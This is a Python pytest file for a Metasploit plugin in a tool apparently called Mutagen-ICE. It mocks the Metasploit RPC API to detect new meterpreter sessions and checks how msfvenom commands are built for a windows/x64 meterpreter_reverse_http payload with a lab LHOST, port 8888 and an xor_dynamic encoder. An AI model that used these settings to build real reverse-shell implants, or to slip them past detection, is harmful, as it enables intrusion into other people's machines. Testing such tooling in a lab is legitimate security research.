from __future__ import annotations

import importlib.util
import json
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import msgpack
import pytest

from mutagen_ice.callbacks import CallbackError, available_callbacks, create_callback
from mutagen_ice.config import CallbackConfig, load_config

REPO_ROOT = Path(__file__).resolve().parents[1]
PLUGIN_DIR = REPO_ROOT / "plugin" / "metasploit"


def _callback_module():
    create_callback(
        CallbackConfig(
            type="metasploit",
            options={"host": "127.0.0.1", "port": 55552, "password": "mutagen"},
        )
    )
    return sys.modules["plugin.metasploit.callback"]


def _load_agent_compile():
    name = "test_metasploit_agent_compile"
    if name in sys.modules:
        return sys.modules[name]
    spec = importlib.util.spec_from_file_location(name, PLUGIN_DIR / "agent_compile.py")
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


def test_metasploit_callback_registered_and_example_config_loads():
    assert "metasploit" in available_callbacks()
    cfg = load_config(PLUGIN_DIR / "config.json")
    assert cfg.project_id == "metasploit"
    assert cfg.source_path == Path("/home/dobin/repos/metasploit-framework")
    assert cfg.repo_path == Path("/home/dobin/repos/Mutagen-ICE/.mutagen/metasploit/repo")
    assert cfg.work_dir == Path("/home/dobin/repos/Mutagen-ICE/.mutagen/metasploit")
    assert cfg.exe_path == "tmp/msf_http_8888.exe"
    assert cfg.build_command and cfg.build_command[0].endswith("agent_compile.py")
    check = cfg.functionality_check
    assert check is not None and check.callback is not None
    assert check.callback.type == "metasploit"
    assert check.callback.options["host"] == "127.0.0.1"
    assert check.callback.options["port"] == 55552
    assert check.callback.options["endpoint"] == "/api/"
    assert check.callback.options["username"] == "msf"
    assert check.callback.options["password"] == "mutagen"
    assert check.callback.options["ssl"] is False
    assert check.callback.timeout_s == 60

    module = _load_agent_compile()
    parsed = module.parse_args(cfg.build_command[1:])
    assert parsed.root == "."
    assert parsed.payload == "windows/x64/meterpreter_reverse_http"
    assert parsed.lhost == "192.168.88.13"
    assert parsed.lport == 8888
    assert parsed.format == "exe"
    assert parsed.out == "tmp/msf_http_8888.exe"


def test_metasploit_staged_example_config_loads():
    cfg = load_config(PLUGIN_DIR / "config_staged.json")
    assert cfg.project_id == "metasploit_staged"
    assert cfg.source_path == Path("/home/dobin/repos/metasploit-framework")
    assert cfg.repo_path == Path("/home/dobin/repos/Mutagen-ICE/.mutagen/metasploit_staged/repo")
    assert cfg.work_dir == Path("/home/dobin/repos/Mutagen-ICE/.mutagen/metasploit_staged")
    assert cfg.exe_path == "tmp/msf_http_8888.exe"
    assert cfg.build_command and cfg.build_command[0].endswith("agent_compile.py")
    check = cfg.functionality_check
    assert check is not None and check.callback is not None
    assert check.callback.type == "metasploit"
    assert check.callback.options["port"] == 55552

    module = _load_agent_compile()
    parsed = module.parse_args(cfg.build_command[1:])
    assert parsed.root == "."
    assert parsed.payload == "windows/x64/meterpreter/reverse_http"
    assert parsed.lhost == "192.168.88.13"
    assert parsed.lport == 8888
    assert parsed.format == "exe"
    assert parsed.out == "tmp/msf_http_8888.exe"


def _ruby_strings(value):
    """Mimic msgpack-ruby encoding Ruby String values as bin fields."""
    if isinstance(value, str):
        return value.encode("utf-8")
    if isinstance(value, list):
        return [_ruby_strings(item) for item in value]
    if isinstance(value, dict):
        return {_ruby_strings(key): _ruby_strings(item) for key, item in value.items()}
    return value


class _RPCServer:
    def __init__(self, module, username="msf", password="mutagen", token="TEMPtoken"):
        self.module = module
        self.username = username
        self.password = password
        self.token = token
        self.sessions: dict[int, dict] = {}
        self.requests: list[list] = []
        self.invalid_token_once = False
        self.bad_body: bytes | None = None
        self.httpd: ThreadingHTTPServer | None = None
        self.thread: threading.Thread | None = None

    def start(self):
        outer = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, format, *args):  # noqa: A003
                pass

            def _send_raw(self, status: int, body: bytes):
                self.send_response(status)
                self.send_header("Content-Type", "binary/message-pack")
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Connection", "close")
                self.end_headers()
                self.wfile.write(body)

            def _send_msgpack(self, status: int, payload):
                body = msgpack.packb(_ruby_strings(payload), use_bin_type=True)
                self._send_raw(status, body)

            def do_POST(self):  # noqa: N802
                length = int(self.headers.get("Content-Length", "0"))
                raw = self.rfile.read(length)
                if outer.bad_body is not None:
                    self._send_raw(200, outer.bad_body)
                    return
                request = msgpack.unpackb(raw, raw=False, strict_map_key=False)
                outer.requests.append(request)
                method = request[0]
                if method == "auth.login":
                    user, password = request[1], request[2]
                    if user == outer.username and password == outer.password:
                        self._send_msgpack(200, {"result": "success", "token": outer.token})
                    else:
                        self._send_msgpack(
                            401,
                            {
                                "error": True,
                                "error_code": 401,
                                "error_message": "Login Failed",
                            },
                        )
                    return
                if method == "session.list":
                    token = request[1]
                    if token != outer.token or outer.invalid_token_once:
                        outer.invalid_token_once = False
                        self._send_msgpack(
                            500,
                            {
                                "error": True,
                                "error_code": 500,
                                "error_message": "Invalid Authentication Token",
                            },
                        )
                        return
                    self._send_msgpack(200, dict(outer.sessions))
                    return
                self._send_msgpack(
                    500,
                    {"error": True, "error_code": 500, "error_message": f"Unknown method {method}"},
                )

        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()
        return self

    @property
    def port(self) -> int:
        assert self.httpd is not None
        return self.httpd.server_address[1]

    def close(self):
        if self.httpd is not None:
            self.httpd.shutdown()
            self.httpd.server_close()
            self.httpd = None
        if self.thread is not None:
            self.thread.join(timeout=2)
            self.thread = None


def test_metasploit_callback_snapshot_and_wait_for_new_session():
    module = _callback_module()
    server = _RPCServer(module).start()
    try:
        server.sessions = {
            1: {
                "type": "meterpreter",
                "tunnel_local": "192.168.88.13:8888",
                "tunnel_peer": "192.168.88.14:53381",
                "via_exploit": "exploit/multi/handler",
                "via_payload": "payload/windows/x64/meterpreter_reverse_http",
                "desc": "Meterpreter",
                "info": "hacker @ WIN11",
                "workspace": "",
                "session_host": "192.168.88.14",
                "session_port": 53381,
                "target_host": "",
                "username": "dobin",
                "uuid": "1izkzg0k",
                "exploit_uuid": "kwqiuta7",
                "routes": "",
                "arch": "x64",
                "platform": "windows",
            }
        }
        client = create_callback(
            CallbackConfig(
                type="metasploit",
                timeout_s=2,
                poll_interval_s=0.05,
                options={
                    "host": "127.0.0.1",
                    "port": server.port,
                    "endpoint": "/api/",
                    "username": "msf",
                    "password": "mutagen",
                    "ssl": False,
                    "request_timeout_s": 5,
                },
            )
        )
        before = client.snapshot()
        assert before == {"1"}
        existing = client.list_callbacks()
        assert len(existing) == 1
        assert existing[0]["id"] == "1"
        assert existing[0]["sid"] == 1
        assert existing[0]["kind"] == "session"
        assert existing[0]["uuid"] == "1izkzg0k"
        assert existing[0]["platform"] == "windows"

        server.sessions[2] = {
            "type": "meterpreter",
            "desc": "Meterpreter",
            "info": "hacker @ WIN11",
            "username": "dobin",
            "uuid": "newuuid1",
            "session_host": "192.168.88.14",
            "session_port": 53382,
            "platform": "windows",
            "arch": "x64",
        }
        new_callback = client.wait_for_new_callback(before, timeout_s=2)
        assert new_callback is not None
        assert new_callback["id"] == "2"
        assert new_callback["sid"] == 2
        assert new_callback["kind"] == "session"
        assert new_callback["uuid"] == "newuuid1"

        assert server.requests[0][:3] == ["auth.login", "msf", "mutagen"]
        assert server.requests[1][0] == "session.list"
        assert server.requests[1][1] == "TEMPtoken"
    finally:
        server.close()


def test_metasploit_callback_reauths_on_expired_token():
    module = _callback_module()
    server = _RPCServer(module).start()
    try:
        client = create_callback(
            CallbackConfig(
                type="metasploit",
                timeout_s=1,
                poll_interval_s=0.05,
                options={
                    "host": "127.0.0.1",
                    "port": server.port,
                    "username": "msf",
                    "password": "mutagen",
                    "request_timeout_s": 5,
                },
            )
        )
        assert client.list_callbacks() == []
        server.invalid_token_once = True
        server.sessions[7] = {"type": "shell", "uuid": "u7", "platform": "windows"}
        callbacks = client.list_callbacks()
        assert [cb["id"] for cb in callbacks] == ["7"]
        assert [req[0] for req in server.requests] == [
            "auth.login",
            "session.list",
            "session.list",
            "auth.login",
            "session.list",
        ]
    finally:
        server.close()


def test_metasploit_callback_reports_auth_and_config_errors():
    module = _callback_module()
    server = _RPCServer(module).start()
    try:
        bad = create_callback(
            CallbackConfig(
                type="metasploit",
                options={
                    "host": "127.0.0.1",
                    "port": server.port,
                    "username": "msf",
                    "password": "wrong",
                    "request_timeout_s": 5,
                },
            )
        )
        with pytest.raises(CallbackError, match="Login Failed"):
            bad.list_callbacks()

        missing = create_callback(
            CallbackConfig(
                type="metasploit",
                options={
                    "host": "127.0.0.1",
                    "port": server.port,
                    "username": "msf",
                },
            )
        )
        with pytest.raises(CallbackError, match="password is not configured"):
            missing.list_callbacks()
    finally:
        server.close()


def test_metasploit_callback_reports_invalid_msgpack():
    module = _callback_module()
    server = _RPCServer(module).start()
    server.bad_body = b"\xdb\x00\x00\x00\x05ab"
    try:
        client = create_callback(
            CallbackConfig(
                type="metasploit",
                options={
                    "host": "127.0.0.1",
                    "port": server.port,
                    "username": "msf",
                    "password": "mutagen",
                    "request_timeout_s": 5,
                },
            )
        )
        with pytest.raises(CallbackError, match="invalid MessagePack"):
            client.list_callbacks()
    finally:
        server.close()


def test_metasploit_agent_compile_builds_msfvenom_command(tmp_path):
    module = _load_agent_compile()
    root = tmp_path / "msf"
    (root / "lib").mkdir(parents=True)
    (root / "modules").mkdir(parents=True)
    (root / "msfvenom").write_text("#!/usr/bin/env ruby\n", encoding="utf-8")
    args = module.parse_args(
        [
            "--root", str(root),
            "--payload", "windows/x64/meterpreter_reverse_http",
            "--lhost", "192.168.88.13",
            "--lport", "8888",
            "--format", "exe",
            "--encoder", "x64/xor_dynamic",
            "--iterations", "2",
            "--option", "HttpUserAgent=Mozilla/5.0",
            "--option", "EXITFUNC=thread",
            "--out", "out.exe",
        ]
    )
    cmd, datastore = module.build_command(root, "/usr/bin/ruby", args)
    assert cmd[0:4] == ["/usr/bin/ruby", str(root / "msfvenom"), "-p", args.payload]
    assert datastore == [
        ("LHOST", "192.168.88.13"),
        ("LPORT", "8888"),
        ("HttpUserAgent", "Mozilla/5.0"),
        ("EXITFUNC", "thread"),
    ]
    assert "LHOST=192.168.88.13" in cmd
    assert "LPORT=8888" in cmd
    assert "HttpUserAgent=Mozilla/5.0" in cmd
    assert "EXITFUNC=thread" in cmd
    assert cmd[cmd.index("-e") + 1] == "x64/xor_dynamic"
    assert cmd[cmd.index("-i") + 1] == "2"
    assert cmd[cmd.index("-f") + 1] == "exe"
    assert cmd[cmd.index("-o") + 1] == "out.exe"


def test_metasploit_agent_compile_runs_candidate_msfvenom(tmp_path, capsys):
    module = _load_agent_compile()
    root = tmp_path / "msf"
    (root / "lib").mkdir(parents=True)
    (root / "modules").mkdir(parents=True)
    fake_ruby = tmp_path / "ruby"
    fake_ruby.write_text(
        "#!/bin/sh\n"
        "msf=\"$1\"\n"
        "shift\n"
        "exec \"$msf\" \"$@\"\n",
        encoding="utf-8",
    )
    fake_ruby.chmod(0o755)
    msfvenom = root / "msfvenom"
    msfvenom.write_text(
        "#!/usr/bin/env python3\n"
        "import json, os, sys\n"
        "args = sys.argv[1:]\n"
        "out = args[args.index('-o') + 1]\n"
        "with open(out, 'wb') as fh:\n"
        "    fh.write(b'MZ-fake-payload')\n"
        "with open(out + '.meta.json', 'w') as fh:\n"
        "    json.dump({'args': args, 'bundle': os.environ.get('BUNDLE_GEMFILE')}, fh)\n"
        "print('Payload size: 15 bytes')\n",
        encoding="utf-8",
    )
    msfvenom.chmod(0o755)
    out = tmp_path / "dist" / "msf.exe"

    rc = module.main(
        [
            "--root", str(root),
            "--ruby", str(fake_ruby),
            "--payload", "windows/x64/meterpreter_reverse_http",
            "--lhost", "192.168.88.13",
            "--lport", "8888",
            "--format", "exe",
            "--out", str(out),
        ]
    )
    assert rc == 0
    assert out.read_bytes() == b"MZ-fake-payload"
    meta = json.loads(Path(str(out) + ".meta.json").read_text(encoding="utf-8"))
    assert meta["bundle"] == str(root / "Gemfile")
    assert meta["args"][:5] == [
        "-p",
        "windows/x64/meterpreter_reverse_http",
        "LHOST=192.168.88.13",
        "LPORT=8888",
        "-f",
    ]
    assert str(out) in meta["args"]
    captured = capsys.readouterr()
    assert str(out) in captured.out
